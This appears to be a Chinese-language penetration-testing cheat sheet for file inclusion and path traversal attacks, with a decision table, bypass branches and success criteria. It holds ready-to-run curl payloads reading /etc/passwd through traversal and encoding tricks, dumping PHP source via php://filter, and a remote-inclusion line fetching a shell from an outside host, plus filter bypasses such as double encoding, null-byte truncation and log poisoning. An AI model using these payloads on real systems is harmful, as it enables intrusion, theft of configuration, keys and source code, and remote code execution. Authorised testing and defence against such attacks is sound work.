## 决策表

| 现象 | 类型 | 下一步 |
| --- | --- | --- |
| 改路径报错含文件系统 | 本地包含/读取 | 试绝对路径与穿越 |
| 参数像语言/模板名 | 本地包含 | 换语言包路径、伪协议 |
| 报错含 `include_path` | PHP | `php://filter` 读源码 |
| 可直接包含远程 URL | RFI | 托管 shell，验证执行 |
| 只能读不能包含 | 路径穿越 | 读配置/密钥/源码 |

## 最小可执行串

```bash
# 路径穿越
curl -sS 'TARGET/ENDPOINT?PARAM=../../../../etc/passwd'
curl -sS 'TARGET/ENDPOINT?PARAM=....//....//etc/passwd'
curl -sS 'TARGET/ENDPOINT?PARAM=%2e%2e%2f%2e%2e%2fetc%2fpasswd'

# PHP 伪协议读源码
curl -sS 'TARGET/ENDPOINT?PARAM=php://filter/convert.base64-encode/resource=index.php'

# 远程包含（RFI）
curl -sS 'TARGET/ENDPOINT?PARAM=http://OAST_DOMAIN/shell.txt'
```

## 判据

- `hit`：读到目标文件内容（配置/密钥/源码），或包含后命令执行
- 源码读取：base64 解码后有可读代码
- 假点：路径被规范化后回到原文件；只返回错误页
- 包含执行：请求回连/命令输出，不是仅返回源码

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 穿越被过滤 | 双重编码、`....//`、`..%2f`、绝对路径 |
| 后缀被追加 | 截断（`%00` 旧版）、伪协议、包含日志 |
| 无文件可读 | 转日志投毒/临时文件上传（见 `log-poison.md`） |
| RFI 关闭 | 只做本地读取，找可写文件 |
